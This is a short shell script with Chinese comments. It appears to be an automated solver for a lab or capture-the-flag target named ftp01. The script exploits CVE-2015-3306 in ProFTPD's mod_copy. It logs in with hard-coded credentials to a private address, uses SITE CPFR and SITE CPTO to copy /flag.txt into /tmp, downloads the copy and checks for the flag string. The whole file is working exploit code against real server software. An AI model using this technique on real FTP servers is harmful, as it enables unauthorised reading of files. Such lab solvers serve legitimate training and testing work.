#!/bin/sh
# ftp01 — CVE-2015-3306，在 dev01 内执行
set -eu

echo "[*] ftp01: 使用 ftpop 登录，mod_copy 复制并下载 /flag.txt"
rm -f /tmp/modcopy-flag.txt /tmp/ftp-flag.txt

lftp -u ftpop,FtpPass123! 10.92.30.40 -e '
  set ftp:passive-mode true;
  quote SITE CPFR /flag.txt;
  quote SITE CPTO /tmp/modcopy-flag.txt;
  bye' >/dev/null

lftp -u ftpop,FtpPass123! 10.92.30.40 -e '
  set ftp:passive-mode true;
  get /tmp/modcopy-flag.txt -o /tmp/ftp-flag.txt;
  bye' >/dev/null

out=$(cat /tmp/ftp-flag.txt)
printf '%s\n' "$out"
case "$out" in
  *'FLAG{ftp01'*) echo "[+] ftp01 Flag 已获取"; exit 0 ;;
  *) echo "[-] ftp01 未获取 Flag"; exit 1 ;;
esac
